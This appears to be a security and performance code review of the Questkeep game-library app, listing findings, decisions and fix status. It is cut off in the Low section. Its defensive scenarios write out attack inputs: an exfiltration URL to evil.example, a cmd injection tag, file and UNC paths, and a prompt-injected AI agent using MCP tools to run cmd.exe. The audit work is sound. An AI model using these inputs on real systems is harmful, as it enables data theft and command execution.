# Code review — 2026-12-10

Scope: the whole repository at `9d41815` (about 100k lines of Rust and 83k lines of TypeScript),
reviewed for security, performance and resource use (especially RAM), and code quality.
Method: six parallel read-only reviews by area (plugin system; app shell and entry points; core;
store integrations; UI; native code, build and CI). The findings marked **✔** were also checked
against the code by the orchestrating reviewer. Nothing was built or run, so performance figures
are estimates from the code paths, not measurements.

## Severity scale

| Severity | Meaning |
|---|---|
| **Critical** | Remote or zero-click compromise, or certain data loss. *None found.* |
| **High** | A realistic path to code execution, a broken sandbox promise, a supply-chain risk to all users, or a performance problem every large library hits. |
| **Medium** | Needs a precondition (a malicious plugin, local write access, a crafted file) or causes noticeable slowness or RAM growth in common situations. |
| **Low** | Hardening, edge cases, small leaks, or quality issues with limited impact. |
| **Info** | Observations and by-design trade-offs worth knowing. |

## Summary

| Severity | Count |
|---|---|
| Critical | 0 |
| High | 6 |
| Medium | 27 |
| Low | 30 |
| Info | 9 |

After the decisions, M12 counts as Low (TLS limits it; see its decision).

Overall the code is in good shape. Token handling, the pipe ACL, the `qkplugin:` scheme, zip
extraction, virtualization in the UI, listener cleanup and redaction in logs are all done
carefully (see "Checked and sound" at the end). The weak spots form three clusters:

1. **Plugin permission checks run at only one entry point** (H1, H2, M9–M15): a check exists, but
   some paths around it skip it.
2. **Data from outside is opened or executed without a single checked gate** (H6, M1, M2, M3, L1):
   URIs, paths, script placeholders and SVG markup each reach a system handler or the DOM through
   several unrelated routes.
3. **Whole-library work for single-game changes** (H4, H5, M16–M23): snapshots, list refreshes and
   lookups that read everything when one row changed. This is the main RAM and CPU cost on large
   libraries.

## Fix plan

The decided fixes, grouped into packages that touch separate files. Each package's findings
carry their decision below. Status: **open**, **in progress** (session or branch), or **done**
(commits). Update the status line when a package starts or lands.

**Every package is done when:**
- each of its findings is fixed as decided, with tests for the new behaviour;
- the matching convention checks from rollout group 2 are on (`docs/CONVENTIONS.md`);
- users get a changeset for what they notice (`.changeset/README.md`);
- the wiki is updated where it describes the change;
- UI changes are checked in the hidden app with screenshots, and mockups were shown before
  building visible UI changes;
- `pnpm check` passes.

### Order

```
0a 0b 0c 0d  (refactoring, first)     A  B  (independent, any time)
   │     │                                  │
   ├─ C  F  H                               └─ plugin releases ──┐
   ├─ D ── E                                                     │
   └─ G                          app release with C + F ◄────────┘
```

- **0 before C–H:** the split moves the code the fixes change.
- **B's plugin releases before the app release that enforces H2 and M1:** older apps ignore the new
  manifest fields, so plugins ship first.
- **D before E:** H5's slim list type builds on D's DB changes.

### 0. Refactoring pass (L30)

Moves only, no behaviour change. The four parts touch different files.

| Part | What | Files | Status |
|---|---|---|---|
| 0a | Store helpers into `questkeep-store-api`: URL encoding, HTTP agent, code checks, `SteamAccount` on `WebAccount`, one protobuf reader. `disallowed-methods` for `ureq::Agent::config_builder` outside store-api. | `crates/questkeep-store-api`, `crates/stores/*` | done |
| 0b | One drag-to-reorder helper in `ui/src/lib`, with pointer capture and `pointercancel`. | `settings/AccountsSection`, `CategoriesSection`, `CompletionSection`, `SidebarEditor` | done |
| 0c | Split `library.rs` (sync, sessions, images, categories, ...) and `images/fetcher.rs` by area. | `crates/questkeep-core/src/library*`, `images/` | done |
| 0d | Split `store.ts` (views, selection, events, history), `EditGameDialog.tsx` and `DetailsPanel.tsx` by section. | `ui/src/lib/store.ts`, those two components | done |

### A. Release workflow

**Findings:** H3 (+M6), M8, I5, I6 (README note on the SmartScreen warning).
**Files:** `.github/workflows/release.yml`, `docs/RELEASING.md`, `Cargo.toml` (release profile),
`README.md`.
**Depends on:** nothing.
**Done:**
- the build runs without the key; a separate signing job holds the secrets, from the `release`
  Environment (main only);
- `GH_TOKEN` is set on the `gh` steps only;
- PDBs are attached to the release;
- the README explains the SmartScreen warning;
- a dry run on GitHub passes (dispatched only with the user's OK).

**Status:** done (`329a403`, `85474ec`, `1b20597`); the dry run waits for the `release` Environment setup.

### B. Plugin repositories

**Findings:** H2 (plugin side), M1 (plugin side).
**Repos:** `questkeep-plugin-curseforge`, `-modrinth`, `-recomplauncher`.
**Depends on:** nothing.
**Done:**
- `permissions.http` lists the image hosts (`media.forgecdn.net`, `cdn.modrinth.com`,
  `recompstore.com`; check RecompLauncher's real catalog for others);
- `permissions.launcher.uriSchemes` lists `curseforge`, `modrinth`, `recomplauncher`;
- each plugin is released through its own release process.

**Status:** done: CurseForge, Modrinth and RecompLauncher 0.1.1 released; their registry pull requests wait for review.

### C. Plugin sandbox

**Findings:** H1, H2 (app side), M3, M9, M11, M12, M13, M14, L18, L19, L23, I8.
**Files:** `crates/questkeep-plugins`, `crates/questkeep-store-api/src/sqlite.rs` (M9 only),
`ui/src/components/SourceIcon.tsx` + new `SafeSvg`, `ui/src/lib/extensions`,
`ui/src/lib/pluginThemes.ts`, `userThemes.ts`, `core/src/user_themes.rs`, install dialog.
**Depends on:** 0. Enforcing H2 ships after B's releases.
**Done:**
- the decisions are in place;
- all five store plugins load and scan in the hidden app;
- mockups were shown for the M12 and M13 dialog texts.

**Status:** done (`65c3141`…`c4bab46` on main as cherry-picks). L18 interns the login texts instead of an `Arc`, because `LoginWindow` holds `&'static str`; owning them in store-api is a follow-up.

### D. Core speed and data safety

**Findings:** H4, M16, M18, M19, M20, M21, M22, M23, L14, L15, L16, L17, L25.
**Files:** `crates/questkeep-core` (`activity/`, `db/`, `launcher/`, `library/`,
`auto_categories.rs`, `backup.rs`, `settings.rs`, `live.rs`).
**Depends on:** 0c.
**Done:**
- the decisions are in place;
- snapshot and list timings on the demo library are recorded before and after in the commit
  messages;
- the M20 plan is checked with `EXPLAIN QUERY PLAN`.

**Status:** done. Recorded edit 15 → 0.9 ms, cover job 14 → 0.5 ms on 4,739 entries; M20 needed no change (no per-row scan).

### E. UI speed

**Findings:** H5 (step 1, then step 2), M25, M26, M27, L9, L20, L21, L22.
**Files:** `ui/src/lib/store*`, `components/` (grid, list, details, dialogs, pickers),
`lib/scriptRun.ts`, `TrailerCard.tsx`, the core list type and the `list_games` command for H5 step 2, `GameQuery`
for L21 (also `qk`, MCP and the wiki).
**Depends on:** 0d; H5 step 2 also on D.
**Done:**
- the decisions are in place;
- IPC payload sizes and refresh counts while covers download are measured on the demo library;
- a mockup was shown for M27's error view.

**Status:** done. A whole view is 5.9 MB instead of 14.4 MB over IPC, without a file check per image; 100 arriving covers now read 100 single games (117 KB) instead of 100 whole views (about 1.4 GB).

### F. Entry points

**Findings:** H6, M1 (app side), M2, M4, M15, L1, L2, L7, L8, L11, L12, L13, L28, I9.
**Files:** `core/src/scripts/`, `core/src/platform/`, `core/src/manual.rs`,
`stores/battlenet` + `stores/gog` (M1 URIs), `crates/questkeep-ipc`, `crates/questkeep-cli/src/mcp`,
`src-tauri/src` (commands, `cli_server.rs`, `updates.rs`), `tauri.conf.json` (CSP),
`src-tauri/windows/hooks.nsh`, the install and permission dialogs (M15).
**Depends on:** 0. Enforcing M1 ships after B's releases.
**Done:**
- the decisions are in place;
- the opener and `raw_arg` `disallowed-methods` are on;
- wiki updated (Scripts, Command-Line-qk, Plugin Manifest Reference, the extension API without
  remote fetch);
- a mockup was shown for H6's script editor note.

**Status:** done. The link gate is on main: an app release waits for the 0.1.1 registry pull requests of CurseForge, Modrinth and RecompLauncher. Not tested in a real install: the NSIS PATH change (L28); the same-user pipe check against an elevated Questkeep (M4).

### G. Stores

**Findings:** M10, L3, L4, L5, L6, L10, L24, L29 (Epic batch), I3, I4.
**Files:** `crates/questkeep-store-api` (`sqlite.rs` read path, `auth/`), `crates/stores/*`.
**Depends on:** 0a. M10 and C's M9 both touch `sqlite.rs`, so they are done one after the other.
**Done:**
- the decisions are in place;
- M10's copy logging is visible in a scan of GOG and Lutris where available;
- a fuzz test exists for VDF.

**Status:** done, plus M9 and the store side of M1. GOG https URL tasks keep opening their link.

### H. Native code and imaging

**Findings:** M24, L26, L27, L29 (sweep, `split_path`, `store_compiled`).
**Files:** `crates/questkeep-imaging`, `crates/questkeep-tray-popup`, `scripts/sweep.mjs`,
`AGENTS.md`, `crates/questkeep-plugins` (`plugin_files.rs`, compiled cache; done one after the
other with C).
**Depends on:** 0 (light).
**Done:**
- the decisions are in place;
- the `multiple_unsafe_ops_per_block` and raw-call `disallowed-methods` lints are on;
- the tray popup is checked in the visible test instance.

**Status:** done. The tray popup still needs a check in a visible instance (double click, overflow menu, Narrator).

### Already done

- M5, M7: `95b6c99`.
- M17: `39b1c51`.
- Parts of L27 (SAFETY comments, `c8d2303`) and L29 (`--locked` `95b6c99`, search template
  `19b0abe`).
- The zizmor settings: `b733323`.

---

## High

### H1 ✔ Plugin folder defaults and `read` mounts skip the data-folder check

> **Affects plugins:** see [Fixes that affect plugins](#fixes-that-affect-plugins).

> **Decision (2026-12-10):** one mount check when the plugin loads, for read mounts, chosen folders and folder defaults. A mount that is, contains or lies in the data folder, `plugins/` or `plugin-compiled/` is skipped, logged and shown in the plugin's details. The `filesystem: read` drive mounts stay allowed. In addition, compiled `.cwasm` files load only when their hash matches the one recorded when Questkeep compiled them; otherwise they are compiled again.

**security · `crates/questkeep-plugins/src/manager.rs:1121-1137` (mounts), `:780` (`check_folder`)**

`check_folder` refuses Questkeep's own data folder, but it runs only on folders the user picks
(`:731`, `:771`). `load_providers` builds the mounts from `permissions.read[].path` and from
`folder_path(folder, chosen, …)`. When the user leaves a folder blank, that means the manifest's
`default`, and neither is checked. `protected` also does not cover the data root.

- Scenario: `"folders":[{"key":"d","as":"/d","default":"%APPDATA%/<questkeep data>","write":true}]`
  gets read-write access to the data folder. From there the plugin can:
  - rewrite `plugins.json`;
  - change other plugins' extension JS, which runs with the app's rights;
  - change game scripts or `library.db`;
  - plant `plugin-compiled/<id>/*.cwasm`, which is loaded with `unsafe Component::deserialize`
    (`wasm.rs:699`). That means native code in the Questkeep process on the next start. The
    SAFETY comment there assumes plugins cannot reach that folder.
- A `read` mount of the same folder exposes the database and web-session profiles to a plugin
  that never asked for `filesystem`.
- Fix: one `MountPolicy::check(host_path, writable)` in `load_providers` for every mount (read,
  chosen, default). Refuse a path that is, contains or lies inside the data root, `plugins/` or
  `plugin-compiled/`. Write mounts must never overlap any of them.

### H2 ✔ Image URLs from plugins are fetched without the plugin's host rules

> **Affects plugins:** see [Fixes that affect plugins](#fixes-that-affect-plugins).

> **Decision (2026-12-10):** image URLs from plugins (candidates, and image fields in plugin metadata) must be on a host in `permissions.http`. Release order: first the CurseForge, Modrinth and RecompLauncher plugins with their CDN hosts added, then the check in the next app release.

**security · `crates/questkeep-plugins/src/wasm.rs:1044`, `crates/questkeep-core/src/images/fetcher.rs:412, 1118, 1157`**

`WasmProvider::images` passes `ImageCandidate::Url` through unchanged. The fetcher downloads it
on the shared agent, with redirects followed and no host check.

- Scenario: a plugin with `filesystem: read` reads a secret and returns the cover candidate
  `https://evil.example/?d=<secret>`. That breaks the promise in DECISIONS "Plugin trust" that
  data leaves only through `permissions.http`. It is also host-side SSRF to LAN or localhost
  addresses.
- Metadata, news and achievement URLs shown as `<img>` (`img-src https:`) leak the same way
  (plausible: each field was not traced).
- Fix: keep only URLs that pass `check_url(&sandbox.hosts, …)`. Apply the same rule to URL fields
  in plugin metadata, or proxy them.

### H3 ✔ The updater signing key is visible to every build step in the release job

> **Decision (2026-12-10):** build without the key. A separate signing job downloads the bundles and runs only `tauri signer sign`, with the secrets on that step alone, from a GitHub Environment `release` that only `main` can use (this also fixes M6). Tested with a dry run on GitHub.

**security / supply chain · `.github/workflows/release.yml:118-120`**

`TAURI_SIGNING_PRIVATE_KEY` and its password are job-level `env`. Every step can read them:
tag-pinned third-party actions, `pnpm install`, and every `build.rs` and proc-macro of the roughly
725 crates in the build.

- Scenario: one compromised crate's build script or one re-tagged action steals the key. Its
  owner can then sign updates that every installed Questkeep accepts.
- Related (Medium, see M6): dry runs get the secrets from any branch (`release.yml:32-36`).
- Fix: build without the key. Sign in a separate step or job that only runs `tauri signer sign`,
  with the secret in that step's env. Keep the secrets in a GitHub Environment limited to `main`.

### H4 ✔ Activity snapshots read the whole library for every change

> **Decision (2026-12-10):** scope the snapshots. `attach_copies` and `snapshot_extras` take the target entry ids, and the auto-category worker returns before recording when no auto category exists. The activity log stays the same. Measured before and after on the demo library.

**performance / RAM · `crates/questkeep-core/src/activity/recorder.rs:39-147`, `db/games.rs:496-567`**

Each recorded change takes a "before" and an "after" snapshot:

- `get_entry` calls `attach_copies`, which ignores the slice it is given. It selects every
  combined copy in the library (✔ the query has no id filter) and JSON-parses the metadata of
  every combined game.
- `snapshot_extras` reads all categories, all sorting names and all `launch_profiles` (with a
  correlated subquery).

This runs for a single edit, for every cover or metadata job (`record_long`), and again on the
auto-category worker that every `GamesChanged` wakes.

- Scenario: the first sync adds 5,000 games, 300 of them combined. Every cover job then means
  2 × (all copies + about 3 MB of JSON + 3 full-table scans), and the auto-category pass repeats
  it. Background threads keep taking the single `Mutex<Connection>` away from the UI.
- Fix: `attach_copies(ids)` with `WHERE COALESCE(merged_into,id) IN (SELECT value FROM json_each(?))`;
  scope `snapshot_extras` to the target entries; skip `record_group` when no auto category exists
  (M18).

### H5 ✔ Lists carry full `Game` objects, and every `gamesChanged` reloads the whole view

> **Decision (2026-12-10):** two steps, each measured on the demo library. (1) The UI updates only the changed ids and reloads the view for large batches or changes that can move games in or out of it; covers reload only on an image change the core reports. (2) A slim `GameListItem` for the grid and list; the full `Game` only for the details panel and the edit dialog. `qk --json` and MCP are unchanged.

**performance / RAM · `crates/questkeep-core/src/library.rs:599-606`, `db/games.rs:21-31, 402-477`, `ui/src/lib/store.ts:1207-1211, 1349-1352, 506-522`**

- Core: `list_games` returns the complete `Game` for every row: description, notes, all metadata
  lists, `field_sources`, `extra` and copies. It parses JSON for each row and makes 4 `is_file()`
  calls per game in `resolve_images`.
- UI: every `gamesChanged` event, even one game's new cover, does three things:
  - re-fetches the whole open view (60 ms debounce) and swaps in new objects for every game, which
    redoes `indexById`, all grouping and every downstream effect;
  - re-counts every view;
  - calls `bumpCover(ids)`, which changes `?v=` on every image of those games, so they are
    re-requested and re-decoded even when the artwork did not change.
- Scenario: 3,000–5,000 games while covers download (an event every few seconds). Each event
  sends several to tens of MB of JSON over IPC, makes about 20k file stats, regroups everything,
  and makes covers flicker. Setting the completion status of 50 games reloads 50 covers.
- Fix:
  - a slim `GameListItem` DTO with only what the grid and list show; the full `Game` only for the
    details panel;
  - upsert only the changed ids in the UI (`getGame` for `event.ids`), and refresh fully only for
    changes that affect the filter or sort, or for large batches;
  - an `imagesChanged` signal (or image mtimes in the DTO), so `bumpCover` runs only for real
    artwork changes;
  - check image files lazily.

### H6 Script placeholders are passed to `cmd` without quoting

> **Decision (2026-12-10):** split the arguments template into arguments first (Windows rules), fill the placeholders inside each argument, and pass each with `Command::arg`. `.bat`/`.cmd` files are started directly so Rust's batch escaping applies, and it refuses what it cannot pass safely. One placeholder no longer becomes several arguments; the script editor says so.

**security · `crates/questkeep-core/src/scripts/mod.rs:942-971`, `scripts/runtimes.rs:179-181`, `scripts/variables.rs:221`**

✔ `variables::expand` substitutes `{Placeholders}` into the argument string as-is, then
`add_raw_args` passes it on. `.bat`/`.cmd` scripts run as `cmd /d /c <file> <raw args>`, so `&`,
`|` and `"` in the values are parsed by cmd. `{Tags}`, `{GameName}` and `{Developers}` come from
stores, IGDB and plugins; Steam tags are made by the community.

- Scenario: a tag `x" & calc & "` combined with a script whose args contain `"{Tags}"` runs
  `calc` on Play. Even without cmd, a space or quote in a name splits or injects arguments.
- Severity: High because it turns third-party data into command execution in a feature that runs
  automatically around launches. It needs a user script that uses that placeholder in its
  arguments.
- Fix: quote every expanded value for its target (MSVC argv rules, plus `^`-escaping for cmd), or
  expand per argument into `Command::arg`. Document environment variables (`QK_*`) as the safe
  channel.

---

## Medium

### Execution and opening of untrusted data

**M1 ✔ `open_uri` hands any string to `rundll32 url.dll,FileProtocolHandler`**

> **Affects plugins:** see [Fixes that affect plugins](#fixes-that-affect-plugins).

> **Decision (2026-12-10):** plugins declare their schemes in `permissions.launcher.uriSchemes` (shown at install and update; a new scheme keeps the update out of Update all). Built-in stores have a fixed list in their crates. `open_uri` always refuses `file:`, UNC and drive paths, strings without a scheme, `search-ms:`, `javascript:` and `vbscript:`. Older apps ignore the new field, so the CurseForge, Modrinth and RecompLauncher plugins ship it first, then the app enforces it. Battle.net and GOG build their URIs from checked ids.

`crates/questkeep-core/src/platform/mod.rs:48-71`
- That handler also opens plain paths, UNC paths, `file:`, `search-ms:` and `ms-settings:`.
  Add game checks for https first (`library.rs:2712`), but the launcher (`launcher/mod.rs:523`),
  tools (`library/tools.rs:365`) and launcher-close (`launcher_close.rs:177`) pass store and plugin
  data straight through.
- Concrete sources:
  - ✔ Battle.net `launch_uri` from `%ProgramData%\Battle.net\Agent\aggregate.json`
    (`crates/stores/battlenet/src/lib.rs:485-487`; that folder has a history of loose ACLs, so
    another local user could plant `file:///…/x.exe`);
  - GOG `URLTask` links from `goggame-*.info` in the game folder
    (`crates/stores/gog/src/install.rs:219-223`);
  - a URI play action of `\\host\share\x.exe` runs a remote binary.
- Fix: one scheme allowlist inside `open_uri` (store schemes, `shell:AppsFolder`, `https`,
  `ms-settings:` where it is needed). Reject `file`, `javascript`, `vbscript`, `search-ms` and
  strings without a scheme. In the stores, build URIs from a fixed scheme plus a validated id
  (Battle.net: `battlenet://game/{code}` with `[a-z0-9_]`).

**M2 MCP `add_game` plus `play_game` runs any program, and the tool hints say "harmless"**

> **Decision (2026-12-10):** honest hints and description: `add_game` says it registers a program that `play_game` will start, and is openWorld and not idempotent; `play_game` is openWorld. The hint helper takes named fields, and a test checks that every tool that starts programs is openWorld.

`crates/questkeep-cli/src/mcp/tools.rs:150-157, 295-309, 341-356`
- ✔ `add_game` uses `change()`: not destructive, idempotent, closed world. Its description does not
  say that the program will be started later.
- A prompt-injected agent calls `add_game {executable:"cmd.exe", args:"/c …"}`, then `play_game`.
- The hints are wrong in more places: `idempotentHint: true` on `add_game`, `create_category` and
  `combine_games`; `openWorld: false` on `play_game`.
- Fix: say in the description that it registers a program `play_game` will start. Fix the hints
  with a struct of named fields instead of positional bools. Consider asking the user before the
  first start of an entry added by the command line.

**M3 Plugin SVG icons go into `innerHTML` after a denylist filter**

> **Affects plugins:** see [Fixes that affect plugins](#fixes-that-affect-plugins).

> **Decision (2026-12-10):** one `SafeSvg` component sanitizes with DOMPurify's SVG profile and forbids `style`, `image`, `foreignObject`, external `use` and non-local URL attributes. `currentColor` keeps working. The Rust filter stays as a first pass.

`crates/questkeep-plugins/src/wasm.rs:658` (`sanitize_icon`), `ui/src/components/SourceIcon.tsx:16`
- ✔ The filter blocks `<script`, `on*=`, `javascript:` and `<foreignObject` only. It lets through:
  - `<style>`, which restyles the whole app, for example to hide the permission list of a later
    install dialog;
  - `<image href="https://…">` beacons;
  - `<iframe srcdoc>`;
  - entity-encoded `javascript&#58;`.
- CSP blocks the script cases today, so it is the only line of defence there.
- Fix: render as `<img src="data:image/svg+xml,…">`, as manifest icons already are, or sanitize
  with DOMPurify's SVG profile (already a dependency).

**M4 `qk` / `qk mcp` don't check who owns the pipe they connect to**

> **Decision (2026-12-10):** `qk` checks that the pipe server's process runs as the same user (`GetNamedPipeServerProcessId` and the process token) and refuses a foreign server with a clear error. It connects with `SECURITY_IDENTIFICATION`.

`crates/questkeep-ipc/src/transport/windows.rs:126-144`
- Pipe names are global and derived from the data path. Another local account that creates the
  pipe first receives every request and can send made-up library data straight into an AI agent's
  context. DECISIONS:886 covers only the server side.
- Fix: `GetNamedPipeServerProcessId`, then compare that process's user SID with your own. Also set
  `security_qos_flags(SECURITY_IDENTIFICATION)`.

### Supply chain and CI

**M5 ✔ The toolchain workflow passes every secret to a reusable workflow on `@main`**

> **Decision (2026-12-10):** done in `95b6c99` (one secret by name, pinned to a commit).

`.github/workflows/update-toolchain.yml:17-18`
- `secrets: inherit` to `questkeep/workflows/...@main`, so any push to that repo's `main` gets the
  signing key.
- Fix: pin to a SHA and pass only the token it needs, by name.

**M6 Dry-run releases get the signing secrets from any branch**

> **Decision (2026-12-10):** covered by the H3 decision (main-only Environment).

`release.yml:32-36, 118-120`
- The main-only guard skips dry runs, so anyone with write access can exfiltrate the key through a
  branch with a changed `build.rs`, without review.
- Fix: Environment branch rule, or pass the secrets only when `github.ref == 'refs/heads/main'`.

**M7 Actions are pinned by tag, not by SHA**

> **Decision (2026-12-10):** done in `95b6c99` (all actions pinned to SHAs). The zizmor job checks it, with settings in `.github/zizmor.yml`.

All workflows
- `checkout`, `upload-artifact`, `download-artifact`, `setup-dev-drive`, `mise-action`,
  `rust-cache`.
- Fix: pin full SHAs with a `# vX` comment and let Renovate or Dependabot bump them.

**M8 `GH_TOKEN` (contents: write) is job-level during `pnpm install`**

> **Decision (2026-12-10):** as proposed: `GH_TOKEN` only on the `gh release` steps.

`release.yml:222-228`
- Lifecycle scripts are blocked by pnpm 12 and `@questkeep/changeset` is exempt from the 2-day
  rule, which narrows this.
- Fix: set `GH_TOKEN` only on the `gh release` step.

### Plugin sandbox

**M9 The `sqlite-query` host function has no time or byte budget**

> **Decision (2026-12-10):** as proposed: a `progress_handler` stops the query at the call's deadline, and the result is capped at 16 MB. Larger results return an error to the plugin.

`crates/questkeep-store-api/src/sqlite.rs:77-129`
- Epoch interruption cannot stop host code. A recursive CTE runs forever and holds the store's
  slot mutex, so every later call to that store hangs. `randomblob(1e9)` becomes a 2 GB hex
  string.
- Fix: `progress_handler` with the call's deadline, `set_limit(SQLITE_LIMIT_LENGTH)`, and a cap on
  response bytes.

**M10 ✔ `read_foreign` copies the whole database on any error**

> **Decision (2026-12-10):** open read-only with a 2 s `busy_timeout` (SQLite's own retry). Copy only if it still fails with BUSY, LOCKED, CANTOPEN or READONLY, and only files up to 2 GB; other errors return at once. Each use of the copy is logged at info. Background: the copy started as a precaution for Lutris. Its real case is a WAL database whose `-shm` file can't be created (GOG under ProgramData); no observed lock failure is recorded.

`crates/questkeep-store-api/src/sqlite.rs:18-31`
- The copy fallback should be for locks only. It also happens on "no such table", syntax errors,
  the row cap, and on purpose through plugin SQL.
- Scenario: after a GOG Galaxy schema change, every scan copies `galaxy-2.0.db` (it can be
  hundreds of MB) twice, then fails anyway.
- Fix: fall back only on `SQLITE_BUSY`, `LOCKED`, `CANTOPEN` and `READONLY`, and cap the size of
  the copy.

**M11 WASM resource limits cover one linear memory only**

> **Decision (2026-12-10):** as proposed: also cap memories, tables, table elements and instances, with numbers chosen generously after loading all five plugin builds.

`wasm.rs:1069`
- Only `.memory_size(256 MB)` is set. The `StoreLimits` defaults allow 10,000 memories and tables
  and unlimited table elements.
- Fix: also set `.memories`, `.tables`, `.table_elements` and `.instances`.

**M12 DNS rebinding and private addresses on declared hosts**

> **Decision (2026-12-10):** re-rated **Low**. Plugin HTTP is https-only unless a rule is `http://`, and TLS stops a renamed host from reaching LAN devices. `http://` rules are allowed only for localhost, `127.0.0.1`, `::1` and private-range IPs, with the install dialog saying 'talks to programs on this PC / your local network'. `http://` to an internet host name is refused when the manifest loads. No current plugin is affected.

`wasm.rs:616` (`check_url`)
- Only the host name is checked. `api.evil.com` can resolve to `127.0.0.1` or `192.168.x.x`, and
  IP literals such as `169.254.169.254` are accepted as rules.
- Fix: a resolver that rejects loopback, private and link-local results unless the rule names
  them, and point out IP rules in the install dialog.

**M13 A local install takes over an existing plugin id**

> **Decision (2026-12-10):** warn and ask again. A change of source says 'replaces <name> from the registry' and asks again for write folders and new permissions. The data folder and secrets stay (plugin authors need them), the warning names them, and a backup of the plugin's data is made first.

`manager.rs:470`
- The new copy inherits:
  - `plugin-data/<id>`;
  - the keyring entries `plugin/<id>/*`;
  - folders already approved, including writable ones.
- Folder installs make no backup.
- Fix: warn explicitly ("replaces X from the registry"), and ask again before carrying over
  writable folders or secrets.

**M14 Writable folder mounts are not protected for play actions**

> **Decision (2026-12-10):** as proposed: writable folder mounts join `protected`.

`wasm.rs:266`, `manager.rs:1160`
- A plugin can write `x.exe` into its writable folder and report it as the game. DECISIONS names
  this risk for `/data` only.
- Fix: add writable mounts to `protected`. Play actions remain arbitrary programs by design.

**M15 Theme CSS can restyle security UI and send beacons** *(by design per DECISIONS)*

> **Decision (2026-12-10):** install, update and permission dialogs draw with the default theme in a shadow root that theme CSS can't reach. `url()` in plugin theme CSS may only point at `qkplugin:` or `data:`.

- A theme-only plugin can hide the unreviewed warning and the permissions in the install dialog,
  and call home through `url()` on every start.
- Fix: draw install and permission dialogs with the default theme forced (or in a shadow root).
  Limit theme `url()` to `qkplugin:` and `data:`.

### Core performance, RAM and correctness

**M16 Launch is check-then-act: a double start replaces the session**

> **Decision (2026-12-10):** as proposed: reserve the game in `active` under the lock before starting it.

`crates/questkeep-core/src/launcher/mod.rs:296-347, 389-430`
- A double-click, or the tray and `qk play` at the same moment, starts two processes. The second
  `insert` drops the first session's `stop` sender, so the first tracker thinks the app is
  shutting down and skips post scripts and launcher closing.
- Fix: reserve the id in `active` under the lock before `start_game`.

**M17 ✔ Missing index for session queries and cascades**

> **Decision (2026-12-10):** done in `39b1c51` (migration 26 and the foreign-key index test).

`db/migrations.rs:43`; `db/sessions.rs:159-161, 275-277`, `db/playtime.rs:77`
- `play_sessions` has only a partial index for open sessions, so per-game history, the
  `last_played` recompute and the `ON DELETE CASCADE` scan the whole table.
- Scenario: removing 1,000 games with 50,000 sessions means about 50M row visits.
  `duplicate_dismissals(other_id)` is also unindexed.
- Fix: a migration with `CREATE INDEX … ON play_sessions (game_id, ended_at)` and an index on
  `duplicate_dismissals(other_id)`.

**M18 Auto categories: O(n×m) string comparisons, and a snapshot even with no auto category**

> **Decision (2026-12-10):** as proposed: a `HashSet` built once, and an early return when no auto category exists.

`db/categories.rs:391-393`, `auto_categories.rs:42`
- `ids.iter().any(|id| id.to_string() == game)`: 5,000 × 3,000 is about 15M allocations per
  category.
- Fix: build a `HashSet` once, and return early when no category has an `auto_filter`.

**M19 `resolve_all` holds every entry's parsed metadata in memory**

> **Decision (2026-12-10):** as proposed: chunks of about 200 entries per transaction.

`db/metadata.rs:203-219`
- Two queries per entry, everything kept until written, inside `record_batch`, and run
  synchronously in `save_settings` when the metadata priority changes.
- Scenario: about 150 MB at the peak for 5,000 games × 3 sources.
- Fix: process in chunks of about 200 entries per transaction.

**M20 `category_ids` is a correlated subquery over a UNION view** *(plausible)*

> **Decision (2026-12-10):** measure first with `EXPLAIN QUERY PLAN` on the demo library. Fix with a grouped query only if it scans.

`db/games.rs:30`, `db/migrations.rs:205-214`
- `COALESCE(g.merged_into, g.id) = ?` can't use an index, so it probably scans `game_tags` per
  listed game.
- Fix: confirm with `EXPLAIN QUERY PLAN`. Then use one grouped query merged in Rust, or a
  materialized `entry_id` column.

**M21 `VACUUM INTO` holds the only connection mutex**

> **Decision (2026-12-10):** as proposed: `VACUUM INTO` on a second read-only connection.

`db/mod.rs:89-95`, `backup.rs:354`
- A backup blocks the UI, trackers and fetchers for seconds on a large database.
- Fix: back up through a second read-only connection (WAL allows it).

**M22 `save_game_edits` is 5–8 writes without a transaction**

> **Decision (2026-12-10):** as proposed: a `Database::transaction` helper, used by `save_game_edits` and `store_user_image`.

`library/edit.rs:136-161`, `store_user_image:225-249`
- A failure halfway leaves the edit half saved.
- Fix: a `Database::transaction(|tx| …)` helper, with db functions taking `&Connection`.

**M23 `find_store_game` loads every game of the store to find one**

> **Decision (2026-12-10):** as proposed: a direct lookup by `(source, source_game_id)`.

`library.rs:610-628`
- A `UNIQUE (source, source_game_id)` index already exists.
- Fix: a direct `SELECT`.

**M24 Image decoding: the memory limit doesn't cover the copies after decoding**

> **Decision (2026-12-10):** as proposed: check the decoded size budget before decoding, a lower limit for icons, and resizing without clones.

`crates/questkeep-imaging/src/lib.rs:57-63, 98-106, 159-165, 185-186`
- `max_alloc` limits the decoder's buffer only. After it:
  - `into_rgba8()` (up to 4×),
  - `crop_imm().to_image()`,
  - and the clone in `resize_straight_alpha` follow.
- Scenario: a 60 KB 1-bit 8192×8192 PNG from a site-icon or cover URL peaks around 800 MB, and
  several fetcher threads can do this at once.
- Fix: check `w×h×4` against a budget before decoding, lower the size limit for icons, and resize
  in place or from a view.

### UI correctness and performance

**M25 Resource sources are fresh tuples, so they refetch on every list refresh**

> **Decision (2026-12-10):** as proposed: primitive resource keys or an explicit `equals`.

`components/DetailsPanel.tsx:489-504`, `components/RecentActivityCard.tsx:34-41`
- The comparison is `===`, so every new `props.game` triggers a refetch. That is about 5 IPC calls
  for the open game page each refresh. RecentActivityCard reloads on every `activityAdded` for any
  game.
- Fix: key on primitive strings, or give the memo an explicit `equals`.

**M26 The `query` memo has no `equals`, so unrelated changes reset the list**

> **Decision (2026-12-10):** as proposed: an `equals` on the query memo.

`lib/store.ts:314`, `GameList.tsx:163-174`, `GameGrid.tsx:183-194`, history effect `store.ts:958`
- Resizing a column (on each pointermove), or renaming or arranging views, jumps the list to the
  top and rewrites the current history step.
- Fix: compare with `sameFilters` plus sort, descending and search.

**M27 `createResource` fetchers without error handling, and no `ErrorBoundary`**

> **Decision (2026-12-10):** as proposed: fetchers catch their errors or show `.error`, and pages and dialogs sit in an `ErrorBoundary` with Retry.

`StatisticsPage.tsx:143, 596`, `DuplicatesDialog.tsx:23`, `AppsLauncher.tsx:39`, `CombinePicker.tsx:41`, `GroupMergeDialog.tsx:54`
- Reading an errored resource throws during render.
- Fix: catch in the fetcher or read `.error`, and add an `ErrorBoundary` around pages and dialogs.

*(Script output: `lib/scriptRun.ts:67-85` copies and re-sums the whole output for every line,
O(n²) per run; it stutters around 10k lines. Keep a running total and batch per frame. Counted as
Low, L20.)*

---

## Low

### Security / hardening
- **L1** "Open install folder" and "Open manual" open data-derived paths with the system handler,
